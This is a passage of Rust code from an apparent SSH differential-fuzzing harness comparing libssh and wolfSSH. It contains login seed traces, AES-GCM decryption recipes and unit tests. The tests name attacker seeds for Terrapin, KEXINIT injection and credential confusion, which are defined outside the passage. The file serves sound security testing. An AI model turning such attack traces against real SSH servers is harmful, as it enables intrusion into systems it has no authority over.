) -> Trace<SshProtocolTypes> {
    let mut trace = seed_handshake_two_party_packet_complete(client, server);
    for descriptor in &mut trace.descriptors {
        if descriptor.name == client {
            descriptor.protocol_config.client_key_first = true;
        }
    }
    trace
}

/// `seed_handshake_two_party_packet_complete` with a keyboard-interactive login: the
/// server lists only keyboard-interactive, and both client harnesses take it. One
/// round more each way: the server's INFO_REQUEST, the client's INFO_RESPONSE. A wolfSSH server
/// built without keyboard-interactive cannot serve it.
pub fn seed_handshake_two_party_kbdint(
    client: AgentName,
    server: AgentName,
) -> Trace<SshProtocolTypes> {
    two_party_login(
        client,
        server,
        crate::protocol::LoginMethod::KeyboardInteractive,
        0..7,
        0..6,
    )
}

/// `seed_handshake_two_party_packet_complete` with a publickey login: the
/// server lists only publickey, and both client harnesses sign with keyHonest directly (no
/// query first), so the rounds are the password login's.
pub fn seed_handshake_two_party_publickey(
    client: AgentName,
    server: AgentName,
) -> Trace<SshProtocolTypes> {
    two_party_login(
        client,
        server,
        crate::protocol::LoginMethod::Publickey,
        0..6,
        0..5,
    )
}

/// The packet-granular honest relay, the server listing `login` only, `s2c` and `c2s` its encrypted
/// rounds (see `relay_encrypted`).
fn two_party_login(
    client: AgentName,
    server: AgentName,
    login: crate::protocol::LoginMethod,
    s2c: std::ops::Range<u16>,
    c2s: std::ops::Range<u16>,
) -> Trace<SshProtocolTypes> {
    use SshQueryMatcher::MsgType;
    let mut steps = relay_kex_messages(client, server);
    steps.extend(relay_msg(client, server, MsgType(21), 0)); // server NEWKEYS
    steps.extend(relay_msg(server, client, MsgType(21), 0)); // client NEWKEYS
    steps.extend(relay_encrypted(client, server, s2c, c2s));
    Trace {
        prior_traces: vec![],
        descriptors: two_party_descriptors_login(client, server, Some(login)),
        steps,
        ..Default::default()
    }
}

/// AES-256-GCM counterpart of the (commented-out, legacy ChaCha20)
/// `server_decryption_recipes`, for the AES-GCM
/// flow (mirrors `seed_client_attacker_full_aesgcm`). Decrypts the server's
/// whole s2c stream, epoch by epoch: the GCM invocation counter restarts at 0 at
/// each NewKeys, so it matches the per-epoch packet index directly (no
/// strict/non-strict ambiguity as in the ChaCha20 case).
///
/// Two recipes, of which exactly one yields the server's transcript:
///   * `fn_fold_s2c_transcript_epochs`, when the server's last claim carries the secrets (K, H) of
///     each key exchange (the current instrumentation): every epoch's keys derive from them, so the
///     server's output is compared after a rekey too, and also when the attacker's ECDH key or the
///     key-exchange algorithm was mutated (nothing comes from the wire);
///   * `fn_fold_transcript_first_epoch` otherwise (a vendor built with the older instrumentation,
///     which exposes the session id only): the first epoch, with K from the wire and H from the
///     claim, as below.
///
/// REQUIRES A CLAIMER-INSTRUMENTED SERVER PUT. The exchange hash H is read from
/// the server's completion claim (`fn_claim_exchange_hash`), so a PUT built
/// WITHOUT the `claimer` instrumentation (no `-DHAS_CLAIMS`, hence no session-id
/// claim) yields no H → this recipe errors and is skipped → that PUT's encrypted
/// s2c layer is NOT decoded or compared. In the cross-vendor campaign both
/// libssh0114-asan and wolfssh150-asan are claimer-instrumented, so this holds.
/// KNOWN CONSEQUENCE: the version campaign's `libssh0104-asan` (and
/// `libssh083-asan`, formerly `libssh0803-asan`) are currently NOT claimer-instrumented, so their
/// s2c decryption is inert until they are rebuilt with the claim patch. This is an
/// accepted, documented limitation of sourcing H from the claim (it traded the
/// old wire-reconstruction — which worked for any PUT but desynced under KEXINIT
/// mutation — for correctness-under-mutation on instrumented PUTs).
pub fn server_decryption_recipes_aesgcm(server: AgentName) -> Vec<Term<SshProtocolTypes>> {
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    // Exchange hash H is sourced from the SERVER's own completion claim (its SSH
    // session id) rather than reconstructed from the client KEXINIT. H binds the
    // KEXINIT the server ACTUALLY negotiated, so this is correct for every seed —
    // notably ext_info (curve25519 + ext-info-c), whose KEXINIT differs from the
    // plain AES-GCM offer the old reconstruction hard-coded — and it stays correct
    // under negotiation/downgrade mutation, where a hard-coded reconstructed I_C
    // would desync from the mutated KEXINIT and silently break s2c decryption
    // (the whole encrypted layer would go uncompared). For this first-epoch
    // fallback, the shared secret K is still reconstructed from the wire
    // (attacker's ephemeral priv + server Q_S); only H comes from the claim. See
    // `fn_claim_exchange_hash`. The epochs fold takes both from the claim.
    let exch_hash = term! { fn_claim_exchange_hash(((server, 0))) };
    let key = term! { fn_derive_aes_key_s2c((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };
    let iv = term! { fn_derive_iv_s2c((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };

    // The server's post-NewKeys s2c AES-GCM counter is CONTINUOUS across the whole
    // stream, so the full transcript is only recoverable by concatenating ALL of
    // the server's per-step output drains and peeling continuously from counter 0.
    // Puffin drains after every step, so the drain count varies per trace (and
    // even differs between the two PUTs, which batch their replies differently).
    // The `(server, *)` "concatenate-all" query resolves to EVERY server
    // `RawSshMessageFlight` joined in emission order — the whole s2c stream as one
    // flight — so a SINGLE fold recovers the complete transcript regardless of how
    // many drains there are or how each stack batched them. Exactly one
    // `AlignedTranscript` is emitted per PUT and the two are compared 1:1 (no
    // per-drain prefixes, hence no batching-induced false positives).
    vec![
        term! { fn_fold_s2c_transcript_epochs(((server, *)/RawSshMessageFlight), ((server, 0))) },
        term! { fn_fold_transcript_first_epoch(((server, *)/RawSshMessageFlight), ((server, 0)), (@key), (@iv)) },
    ]
}

/// Differential-fuzzing decryption recipe for a **client** PUT agent (c2s) — the
/// mirror of [`server_decryption_recipes_aesgcm`].
///
/// When the attacker plays the SERVER (the server-attacker seeds / client-parser
/// fuzzing), the PUT is the client and its post-NewKeys output (SERVICE_REQUEST,
/// USERAUTH_REQUEST, channel traffic, …) is opaque AES-GCM ciphertext. Without
/// this recipe that whole client→server stream goes uncompared, so the
/// differential only ever saw the clients' plaintext KEX and their claims.
///
/// Key material mirrors the s2c recipe with the roles swapped:
///   * K = ECDH(attacker-server ephemeral private key, Q_C). The server-attacker seeds use the
///     fixed `fn_client_ecdh_privkey` as that key (they send `fn_client_ecdh_pubkey` in
///     KEX_ECDH_REPLY), and Q_C is the client's ephemeral public key, queried exactly as the seed
///     does (`(client, 0)[None]/SshBytes`).
///   * H is sourced from the CLIENT's own completion claim (session id) — both harnesses emit the
///     handshake claim for the client role too — for the same mutation-robustness reason as the s2c
///     recipe.
///   * The c2s key/IV (RFC 4253 §7.2 letters 'C'/'A'), and the direction-agnostic first-epoch fold
///     (a plain GCM peel from counter 0 over the concatenated flight).
///
/// As for the s2c recipe, `fn_fold_c2s_transcript_epochs` decrypts every epoch instead when the
/// client's last claim carries the secrets of its key exchanges; exactly one of the two recipes
/// yields the client's transcript. Without those secrets, if the attacker's ephemeral key was
/// mutated away from `fn_client_ecdh_privkey`, K is wrong, the fold decrypts nothing, and the
/// comparison degrades to the plaintext prefix — the same best-effort behaviour as the s2c recipe.
pub fn client_decryption_recipes_aesgcm(client: AgentName) -> Vec<Term<SshProtocolTypes>> {
    let q_c = term! { (client, 0)[None]/SshBytes };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@q_c)) };
    let exch_hash = term! { fn_claim_exchange_hash(((client, 0))) };
    let key = term! { fn_derive_aes_key_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };
    let iv = term! { fn_derive_iv_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };
    vec![
        term! { fn_fold_c2s_transcript_epochs(((client, *)/RawSshMessageFlight), ((client, 0))) },
        term! { fn_fold_transcript_first_epoch(((client, *)/RawSshMessageFlight), ((client, 0)), (@key), (@iv)) },
    ]
}

#[cfg(test)]
mod tests {
    use std::any::TypeId;

    use puffin::algebra::TermType;
    use puffin::codec::Codec;
    use puffin::fuzzer::bit_mutations::make_message_term;
    use puffin::fuzzer::mutations::MutationConfig;
    use puffin::protocol::ProtocolTypes;
    use puffin::trace::{Action, Spawner, StepNumber, TraceContext};

    use super::*;
    use crate::put_registry::ssh_registry;

    /// Every seed `ABORTS` names is one of the corpora's, and `aborts` takes whole names: the seed,
    /// and the builds of the PUT.
    #[test]
    fn aborts_names_existing_seeds_and_whole_names() {
        let names: Vec<&str> = [build_corpus(), divergent_seeds()]
            .concat()
            .into_iter()
            .map(|(_, name)| name)
            .collect();
        for (seed, _) in ABORTS {
            assert!(names.contains(seed), "{seed} is no seed");
        }
        assert!(aborts(
            "seed_client_attacker_kbdint",
            "wolfssh1420-asan-fix-all"
        ));
        assert!(!aborts(
            "seed_client_attacker_kbdint_2round",
            "wolfssh1420-asan-fix-all"
        ));
        assert!(!aborts("seed_client_attacker_kbdint", "wolfssh14201-asan"));
        assert!(!aborts(
            "seed_client_attacker_kbdint",
            "wolfssh1421-asan-fix-all"
        ));
    }

    /// Emits the H2/H3 out-of-spec banner probe traces to `/tmp/banner_probe/`
    /// for `differential-execute libssh0114 wolfssh150 <trace>`. `#[ignore]`: run
    /// on demand (`cargo test emit_banner_probe_traces -- --ignored`), not in CI.
    #[test]
    #[ignore]
    fn emit_banner_probe_traces() {
        use puffin::libafl::inputs::Input;
        let server = AgentName::first();
        let dir = std::path::Path::new("/tmp/banner_probe");
        std::fs::create_dir_all(dir).unwrap();
        let cases: Vec<(&str, Term<SshProtocolTypes>, Term<SshProtocolTypes>)> = vec![
            // CONTROL: canonical banner through the SAME builder — MUST be 0-diff,
            // else a probe diff is a builder artifact, not a stack divergence.
            (
                "banner_control",
                term! { fn_puffin_banner },
                term! { fn_puffin_id },
            ),
            (
                "banner_oversized",
                term! { fn_banner_wire_oversized },
                term! { fn_vc_oversized },
            ),
            (
                "banner_ctrl",
                term! { fn_banner_wire_ctrl },
                term! { fn_vc_ctrl },
            ),
        ];
        for (name, wire, vc) in cases {
            let trace = banner_probe_seed(server, wire, vc);
            trace
                .to_file(dir.join(format!("{name}.trace")))
                .unwrap_or_else(|e| panic!("write {name}: {e}"));
            println!("wrote /tmp/banner_probe/{name}.trace");
        }
    }

    /// Materialises the four by-design DIVERGENT probe reproducers to
    /// `/tmp/eval_probes/` so they can be replayed with
    /// `differential-execute libssh0114 wolfssh150 <trace>`:
    ///   * `bad_service`       — USERAUTH_REQUEST with service != "ssh-connection" (wolfSSH
    ///     accepts, libssh rejects; RFC 4252 §5),
    ///   * `unknown_msg`       — unknown high-numbered message pre-auth (libssh tolerates per
    ///     §11.4, wolfSSH aborts),
    ///   * `dh_bad_exponent`   — DH e=0 (both reject: a true 0-diff control),
    ///   * `kexinit_injection` — traffic during an incomplete peer-initiated rekey (RFC 4253 §7.1;
    ///     wolfSSH processes, libssh withholds).
    ///
    /// These seeds are deliberately kept OUT of the 0-diff differential corpus —
    /// they diverge BY DESIGN, so registering them would break the corpus-
    /// composition invariant (see `differential_corpus_composition_invariant`).
    /// This emitter is the supported way to produce them for a demonstration /
    /// evaluation run. `#[ignore]`: it writes files to disk on demand
    /// (`cargo test emit_eval_probe_traces -- --ignored`), so it is not part of CI.
    #[test]
    #[ignore]
    fn emit_eval_probe_traces() {
        use puffin::libafl::inputs::Input;
        let server = AgentName::first();
        let dir = std::path::Path::new("/tmp/eval_probes");
        std::fs::create_dir_all(dir).unwrap();
        let cases: Vec<(&str, Trace<SshProtocolTypes>)> = vec![
            ("bad_service", seed_client_attacker_bad_service(server)),
            ("unknown_msg", seed_client_attacker_unknown_msg(server)),
            (
                "dh_bad_exponent",
                seed_client_attacker_dh_bad_exponent(server),
            ),
            (
                "kexinit_injection",
                seed_client_attacker_kexinit_injection(server),
            ),
        ];
        for (name, trace) in cases {
            trace
                .to_file(dir.join(format!("{name}.trace")))
                .unwrap_or_else(|e| panic!("write {name}: {e}"));
            println!("wrote /tmp/eval_probes/{name}.trace");
        }
    }

    /// Materialises the server-attacker seed (attacker plays the SERVER, the PUT is
    /// the CLIENT) to `/tmp/server_attacker/` for a CLIENT-side differential run:
    /// `differential-execute libssh0114 wolfssh150 /tmp/server_attacker/<name>.trace`.
    /// Kept out of the differential corpus (see `build_corpus`); this emitter is the
    /// supported way to produce it for evaluating client-side (c2s) comparison.
    /// `#[ignore]`: writes files on demand
    /// (`cargo test emit_server_attacker_trace -- --ignored`), not part of CI.
    #[test]
    #[ignore]
    fn emit_server_attacker_trace() {
        use puffin::libafl::inputs::Input;
        let client = AgentName::first();
        let dir = std::path::Path::new("/tmp/server_attacker");
        std::fs::create_dir_all(dir).unwrap();
        let name = "seed_server_attacker_full_aesgcm";
        seed_server_attacker_full_aesgcm(client)
            .to_file(dir.join(format!("{name}.trace")))
            .unwrap_or_else(|e| panic!("write {name}: {e}"));
        println!("wrote /tmp/server_attacker/{name}.trace");
    }

    /// Materialises the session-requests seed to `/tmp/session_requests/` for
    /// `differential-execute`. `#[ignore]`: on-demand, not part of CI.
    #[test]
    #[ignore]
    fn emit_session_requests_trace() {
        use puffin::libafl::inputs::Input;
        let server = AgentName::first().next();
        let dir = std::path::Path::new("/tmp/session_requests");
        std::fs::create_dir_all(dir).unwrap();
        let name = "seed_client_attacker_session_requests";
        seed_client_attacker_session_requests(server)
            .to_file(dir.join(format!("{name}.trace")))
            .unwrap_or_else(|e| panic!("write {name}: {e}"));
        println!("wrote /tmp/session_requests/{name}.trace");
    }

    /// Materialises the data-dependent round-trip seeds to `/tmp/roundtrip_seeds/`
    /// for `differential-execute`. `#[ignore]`: on-demand, not part of CI.
    #[test]
    #[ignore]
    fn emit_roundtrip_seeds() {
        use puffin::libafl::inputs::Input;
        let a = AgentName::first();
        let dir = std::path::Path::new("/tmp/roundtrip_seeds");
        std::fs::create_dir_all(dir).unwrap();
        for (name, trace) in [
            ("rekey_complete", seed_client_attacker_rekey_complete(a)),
            ("server_session", seed_server_attacker_session_aesgcm(a)),
            ("pubkey_query", seed_client_attacker_pubkey_query(a)),
            ("flow_control", seed_client_attacker_flow_control(a)),
        ] {
            trace
                .to_file(dir.join(format!("{name}.trace")))
                .unwrap_or_else(|e| panic!("write {name}: {e}"));
            println!("wrote /tmp/roundtrip_seeds/{name}.trace");
        }
    }

    /// Materialises the two-party relay seeds (a real client PUT against a real
    /// server PUT) to `/tmp/two_party/` for `-T <put> display-execute`, e.g. to
    /// check that a client-harness change did not shift their relay step
    /// alignment. `#[ignore]`: on-demand (`cargo test emit_two_party_traces --
    /// --ignored`), not part of CI.
    #[test]
    #[ignore]
    fn emit_two_party_traces() {
        use puffin::libafl::inputs::Input;
        let client = AgentName::first();
        let server = client.next();
        let dir = std::path::Path::new("/tmp/two_party");
        std::fs::create_dir_all(dir).unwrap();
        let cases: Vec<(&str, Trace<SshProtocolTypes>)> = vec![
            (
                "handshake_two_party",
                seed_handshake_two_party(client, server),
            ),
            (
                "handshake_two_party_packet_complete",
                seed_handshake_two_party_packet_complete(client, server),
            ),
            ("terrapin_attempt", seed_terrapin_attempt(client, server)),
            ("terrapin_packet", seed_terrapin_packet(client, server)),
            ("terrapin_s2c", seed_terrapin_s2c(client, server)),
        ];
        for (name, trace) in cases {
            trace
                .to_file(dir.join(format!("{name}.trace")))
                .unwrap_or_else(|e| panic!("write {name}: {e}"));
            println!("wrote /tmp/two_party/{name}.trace");
        }
    }

    /// E.A — corpus-composition invariant (CI guard for the "0-diff corpus stays
    /// 0-diff" property, WITHOUT needing to run PUTs).
    ///
    /// The differential corpus MUST contain only seeds that are 0-diff on the
    /// libssh-vs-wolfSSH pair (raw, or 0-diff after a documented shadow). A future
    /// edit that registers a by-design-DIVERGENT probe here would silently break
    /// that invariant: the divergent seed is consumed as an objective on load and
    /// starves/floods the differential campaign (observed empirically). This test
    /// fails loudly if that happens.
    ///
    /// `build_corpus()` is the differential set (the `default` corpus); the
    /// `with-divergent` corpus is checked for (2) and (3) too. Runtime 0-diff verification itself
    /// is an integration check (needs both built PUTs) done by the campaign scripts /
    /// differential-execute; this unit test guards the *composition* that must hold for that to
    /// pass.
    #[test]
    fn differential_corpus_composition_invariant() {
        let names: Vec<&str> = build_corpus().into_iter().map(|(_, n)| n).collect();

        // (1) the legit flows that MUST be present (incl. this session's additions).
        for want in [
            "seed_client_attacker_full_aesgcm",
            "seed_client_attacker_pubkey_aesgcm",
            "seed_client_attacker_forwarding", // fwd flow (port-echo shadowed)
            "seed_server_attacker_full_aesgcm", // CLIENT-parser differential (c2s)
            "seed_client_attacker_session_requests", // several dependent round-trips
            "seed_client_attacker_rekey_complete", // keys from the server's rekey replies
            "seed_server_attacker_session_aesgcm", // replies built from the client's c2s
            "seed_client_attacker_pubkey_query", // signs the blob echoed in PK_OK
            "seed_client_attacker_flow_control", // data sized from the server's window
        ] {
            assert!(
                names.contains(&want),
                "differential corpus is missing legit seed {want:?}; corpus={names:?}"
            );
        }

        // (2) the by-design DIVERGENT probe seeds that must NEVER be registered in
        // ANY corpus (they diverge on purpose and would starve/flood a campaign).
        // Each is kept only as a callable reproducer (see the create_corpus NOTE).
        for forbidden in [
            "seed_client_attacker_bad_service", // auth-service divergence repro
            "seed_client_attacker_unknown_msg", // item-7 pre-auth unknown message
            "seed_client_attacker_dh_bad_exponent", // item-1 out-of-range DH exponent
        ] {
            assert!(
                !names.contains(&forbidden),
                "DIVERGENT probe {forbidden:?} must NOT be in the corpus (would break \
                 the 0-diff invariant); corpus={names:?}"
            );
        }

        // the password-change positive control is a divergent seed
        assert!(divergent_seeds()
            .iter()
            .any(|(_, n)| *n == "seed_client_attacker_passwd_change"));
        assert!(!names.contains(&"seed_client_attacker_passwd_change"));

        // (3) no duplicate registration (a dup would double-load / skew campaigns).
        let mut sorted = names.clone();
        sorted.sort_unstable();
        sorted.dedup();
        assert_eq!(
            sorted.len(),
            names.len(),
            "duplicate seed name(s) in the corpus; corpus={names:?}"
        );

        // (4) sanity: the differential corpus is non-trivial.
        assert!(
            names.len() >= 4,
            "differential corpus unexpectedly small: {names:?}"
        );

        // (5) `with-divergent` = the differential corpus + the divergent seeds: it
        // contains every default seed, no forbidden probe and no duplicate.
        let mut all: Vec<&str> = build_corpus().into_iter().map(|(_, n)| n).collect();
        all.extend(divergent_seeds().into_iter().map(|(_, n)| n));
        for name in &names {
            assert!(
                all.contains(name),
                "with-divergent lacks default seed {name:?}"
            );
        }
        for forbidden in [
            "seed_client_attacker_bad_service",
            "seed_client_attacker_unknown_msg",
            "seed_client_attacker_dh_bad_exponent",
        ] {
            assert!(
                !all.contains(&forbidden),
                "DIVERGENT probe {forbidden:?} must NOT be in with-divergent either"
            );
        }
        let mut sorted = all.clone();
        sorted.sort_unstable();
        sorted.dedup();
        assert_eq!(
            sorted.len(),
            all.len(),
            "duplicate seed name(s) in with-divergent: {all:?}"
        );
    }

    /// The seeds of the `default` and `with-divergent` corpora.
    fn all_seeds() -> Vec<(Trace<SshProtocolTypes>, &'static str)> {
        let mut seeds = build_corpus();
        seeds.extend(divergent_seeds());
        seeds
    }

    /// The labels `term` reads.
    fn labels_read(term: &Term<SshProtocolTypes>) -> Vec<String> {
        term.into_iter()
            .filter_map(|t| match &t.term {
                DYTerm::Variable(v) => match &v.query.source {
                    Some(Source::Label(Some(label))) => Some(label.clone()),
                    _ => None,
                },
                DYTerm::Application(..) => None,
            })
            .collect()
    }

    /// A step reads only labels it precomputed itself, each before it is read: nothing in a
    /// sealed step depends on another step having run its precomputations.
    #[test]
    fn sealed_steps_are_self_contained() {
        let mut sealed = 0;
        for (trace, name) in all_seeds() {
            for (index, step) in trace.steps.iter().enumerate() {
                let Action::Input(input) = &step.action else {
                    continue;
                };
                sealed += usize::from(!input.precomputations.is_empty());
                let mut known: Vec<String> = Vec::new();
                for precomputation in &input.precomputations {
                    for label in labels_read(&precomputation.recipe) {
                        assert!(
                            known.contains(&label),
                            "{name} step {index}: a precomputation reads {label} before it is set"
                        );
                    }
                    known.extend(precomputation.label.clone());
                }
                for label in labels_read(&input.recipe) {
                    assert!(
                        known.contains(&label),
                        "{name} step {index}: the recipe reads {label}, not precomputed"
                    );
                }
            }
        }
        assert!(sealed > 50, "only {sealed} sealed steps: vacuous");
    }

    /// The differential compares the knowledge of the whitelisted types: a precomputed value
    /// of such a type would be compared between the PUTs although no PUT produced it.
    #[test]
    fn precomputations_produce_no_differential_type() {
        let whitelist = SshProtocolTypes::differential_fuzzing_whitelist()
            .expect("the SSH differential has a whitelist");
        for (trace, name) in all_seeds() {
            for step in &trace.steps {
                let Action::Input(input) = &step.action else {
                    continue;
                };
                for precomputation in &input.precomputations {
                    let ty: TypeId = precomputation.recipe.get_type_shape().clone().into();
                    assert!(
                        !whitelist.contains(&ty),
                        "{name}: {:?} produces a compared type",
                        precomputation.label
                    );
                }
            }
        }
    }

    /// The `default` seeds stay within the rules of puffin's mutation caps (`TermConstraints`):
    /// a recipe over `max_term_size / 2` stops being safely selectable, and a trace within 2
    /// steps of `max_result_trace_length` leaves `RepeatMutator` no room (F-41).
    #[test]
    fn default_seeds_respect_the_mutation_caps() {
        let config = MutationConfig::default();
        for (trace, name) in build_corpus() {
            assert!(
                trace.steps.len() + 2 <= config.max_result_trace_length,
                "{name}: {} steps",
                trace.steps.len()
            );
            for (index, step) in trace.steps.iter().enumerate() {
                let Action::Input(input) = &step.action else {
                    continue;
                };
                let size = input.recipe.size();
                assert!(
                    2 * size <= config.term_constraints.max_term_size,
                    "{name} step {index}: {size} nodes"
                );
            }
        }
    }

    fn evaluation_context() -> TraceContext<SshProtocolBehavior> {
        TraceContext::new(Spawner::new(ssh_registry()))
    }

    /// The KEXINIT terms of the seeds put on the wire exactly what the fixed builders did.
    #[test]
    fn kexinit_terms_encode_like_the_fixed_builders() {
        let ctx = evaluation_context();
        let cookie = term! { fn_placeholder_16bytes };
        for (built, fixed) in [
            (
                client_kexinit_aesgcm(&cookie),
                term! { fn_client_kexinit_aesgcm((@cookie)) },
            ),
            (
                server_kexinit_aesgcm(&cookie),
                term! { fn_server_kexinit_aesgcm((@cookie)) },
            ),
        ] {
            assert_eq!(built.evaluate(&ctx).unwrap(), fixed.evaluate(&ctx).unwrap());
        }
    }

    /// `fn_kex_init` is `[opaque]`: puffin re-reads an argument carrying a payload. A payload of
    /// another size in a name-list argument must survive that read, and the message must write
    /// the length of the new list and leave the next field intact.
    #[test]
    fn kexinit_payload_in_a_name_list_keeps_the_framing() {
        let ctx = evaluation_context();
        let mut kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
        let DYTerm::Application(_, args) = &mut kexinit.term else {
            unreachable!()
        };
        // the client-to-server encryption list
        args[3].add_payload_with_new(
            b"aes256-gcm@openssh.com".to_vec(),
            b"aes256-gcm@openssh.com,x".to_vec(),
            None,
        );

        let bytes = kexinit.evaluate(&ctx).expect("the argument is re-read");
        let mut reader = puffin::codec::Reader::init(&bytes);
        let Some(SshMessage::KexInit(message)) = SshMessage::read(&mut reader) else {
            panic!("the mutated KEXINIT must still parse");
        };
        assert_eq!(reader.left(), 0);
        assert_eq!(
            message.encryption_algorithms_client_to_server.0.names(),
            ["aes256-gcm@openssh.com", "x"]
        );
        assert_eq!(
            message.encryption_algorithms_server_to_client.0.names(),
            ["aes256-gcm@openssh.com"]
        );
    }

    /// The language lists are arguments like the others: a payload lands in its list, with its
    /// length, and the fields after it stay in place.
    #[test]
    fn kexinit_payload_in_a_language_list_keeps_the_framing() {
        let ctx = evaluation_context();
        for (index, expected_c2s, expected_s2c) in
            [(9, vec!["en"], vec![]), (10, vec![], vec!["en"])]
        {
            let mut kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
            let DYTerm::Application(_, args) = &mut kexinit.term else {
                unreachable!()
            };
            args[index].add_payload_with_new(vec![], b"en".to_vec(), None);

            let bytes = kexinit.evaluate(&ctx).expect("the argument is re-read");
            let mut reader = puffin::codec::Reader::init(&bytes);
            let Some(SshMessage::KexInit(message)) = SshMessage::read(&mut reader) else {
                panic!("the mutated KEXINIT must still parse");
            };
            assert_eq!(reader.left(), 0);
            assert_eq!(message.languages_client_to_server.names(), expected_c2s);
            assert_eq!(message.languages_server_to_client.names(), expected_s2c);
            assert!(!message.first_kex_packet_follows);
        }
    }

    /// A SERVICE_REQUEST sealed under the keys `key` and `iv`, which the step precomputes, with
    /// the `fn_u32_auto` counter.
    fn sealed_service_request_step() -> Step<SshProtocolTypes> {
        let msg = term! { fn_service_request((fn_ssh_userauth)) };
        let (key, iv) = (label_ref::<SshBytes>("key"), label_ref::<SshBytes>("iv"));
        Step {
            agent: AgentName::first(),
            action: Action::Input(InputAction {
                precomputations: vec![
                    Precomputation {
                        label: Some("key".into()),
                        recipe: term! { fn_placeholder_32bytes },
                    },
                    Precomputation {
                        label: Some("iv".into()),
                        recipe: term! { fn_ssh_bytes((fn_bytes_of_len((fn_u32_12)))) },
                    },
                ],
                recipe: term! {
                    fn_encrypt_packet_aesgcm((@msg), (@key), (@iv), (fn_u32_auto))
                },
            }),
        }
    }

    /// What [`sealed_service_request_step`] sends with the counter `counter`.
    fn sealed_service_request(counter: Term<SshProtocolTypes>) -> Term<SshProtocolTypes> {
        term! {
            fn_encrypt_packet_aesgcm(
                (fn_service_request((fn_ssh_userauth))),
                (fn_placeholder_32bytes),
                (fn_ssh_bytes((fn_bytes_of_len((fn_u32_12))))),
                (@counter)
            )
        }
    }

    fn trace_of_steps(steps: Vec<Step<SshProtocolTypes>>) -> Trace<SshProtocolTypes> {
        Trace {
            prior_traces: vec![],
            descriptors: vec![],
            steps,
            ..Default::default()
        }
    }

    fn input_recipe(trace: &Trace<SshProtocolTypes>, step: usize) -> &Term<SshProtocolTypes> {
        let Action::Input(input) = &trace.steps[step].action else {
            panic!("step {step} is not an input");
        };
        &input.recipe
    }

    /// The counter argument of a sealed step's recipe.
    fn counter_mut(
        trace: &mut Trace<SshProtocolTypes>,
        step: usize,
    ) -> &mut Term<SshProtocolTypes> {
        let Action::Input(input) = &mut trace.steps[step].action else {
            panic!("step {step} is not an input");
        };
        let DYTerm::Application(_, args) = &mut input.recipe.term else {
            panic!("step {step} is not sealed");
        };
        &mut args[3]
    }

    /// `MakeMessage` on a sealed step: the payload is the packet as the step would send it, with
    /// the keys the step precomputes and its counter numbered, not the `fn_u32_auto` sentinel.
    #[test]
    fn make_message_on_a_sealed_step_keeps_its_keys_and_counter() {
        let mut trace = trace_of_steps(vec![sealed_service_request_step()]);
        let mut ctx = evaluation_context();
        make_message_term(&mut trace, &(StepNumber::new(0, 0), vec![]), &mut ctx).unwrap();

        let recipe = input_recipe(&trace, 0);
        assert!(recipe.payloads.is_some());
        assert_eq!(
            recipe.evaluate(&ctx).unwrap(),
            sealed_service_request(term! { fn_u32_0 })
                .evaluate(&ctx)
                .unwrap()
        );
    }

    /// A bit-level mutation of a sealed step's counter reaches the wire: the renumbering leaves
    /// a `fn_u32_auto` whose payload changed as it is, and the `[opaque]` encryption reads it.
    #[test]
    fn a_mutated_counter_payload_is_not_renumbered() {
        use puffin::libafl::inputs::HasMutatorBytes;

        let mut trace = trace_of_steps(vec![sealed_service_request_step()]);
        let mut ctx = evaluation_context();
        make_message_term(&mut trace, &(StepNumber::new(0, 0), vec![3]), &mut ctx).unwrap();
        let payloads = counter_mut(&mut trace, 0)
            .payloads
            .as_mut()
            .expect("MakeMessage gave the counter a payload");
        let numbered = term! { fn_u32_0 }.evaluate(&ctx).unwrap();
        assert_eq!(payloads.payload_0.mutator_bytes(), numbered.as_slice());
        payloads.payload = term! { fn_u32_5 }.evaluate(&ctx).unwrap().into();
        payloads.set_changed();

        let run = SshProtocolTypes::preprocess_trace(&trace).expect("the step has an auto counter");
        assert_eq!(
            input_recipe(&run, 0).evaluate(&ctx).unwrap(),
            sealed_service_request(term! { fn_u32_5 })
                .evaluate(&ctx)
                .unwrap()
        );
    }

    /// An unchanged payload on a sealed step's counter only holds the position the step had when
    /// `MakeMessage` ran. The renumbering still numbers it, so a packet inserted before the step
    /// moves its counter.
    #[test]
    fn an_unchanged_counter_payload_is_renumbered() {
        let mut trace = trace_of_steps(vec![sealed_service_request_step()]);
        let mut ctx = evaluation_context();
        make_message_term(&mut trace, &(StepNumber::new(0, 0), vec![3]), &mut ctx).unwrap();
        trace.steps.insert(0, sealed_service_request_step());

        let run = SshProtocolTypes::preprocess_trace(&trace).expect("the steps have auto counters");
        assert_eq!(
            input_recipe(&run, 1).evaluate(&ctx).unwrap(),
            sealed_service_request(term! { fn_u32_1 })
                .evaluate(&ctx)
                .unwrap()
        );
    }

    /// (Input steps, Output steps) of a trace.
    fn io_counts(trace: &Trace<SshProtocolTypes>) -> (usize, usize) {
        let inputs = trace
            .steps
            .iter()
            .filter(|s| matches!(s.action, Action::Input(_)))
            .count();
        (inputs, trace.steps.len() - inputs)
    }

    // The credential-confusion seeds must build without panicking and carry the
    // full publickey handshake (8 inputs: banner + kexinit + ecdh + newkeys +
    // svc_req + auth_req + two more: chan_open + chan_req for pubkey_b, two IGNORE
    // pumps for the others), each reply read by an explicit Output.
    // Type-correctness is enforced by the term! macro at compile time; this guards
    // the shape.
    #[test]
    fn credential_confusion_seeds_build() {
        let client = AgentName::first();
        let server = client.next();
        for (trace, name, outputs) in [
            (
                seed_client_attacker_impersonate_honest(server),
                "impersonate_honest",
                5,
            ),
            (
                seed_client_attacker_unauthorized_key(server),
                "unauthorized_key",
                5,
            ),
        ] {
            assert_eq!(io_counts(&trace), (8, outputs), "seed {name} shape");
            assert_eq!(trace.descriptors.len(), 1, "seed {name} descriptor count");
        }
    }

    // The rekey seed keeps its 9-input re-KEX shape after the mutable-KEXINIT
    // enrichment, and the channel-data seed keeps its 12 inputs.
    #[test]
    fn enriched_seeds_shape() {
        let client = AgentName::first();
        let server = client.next();
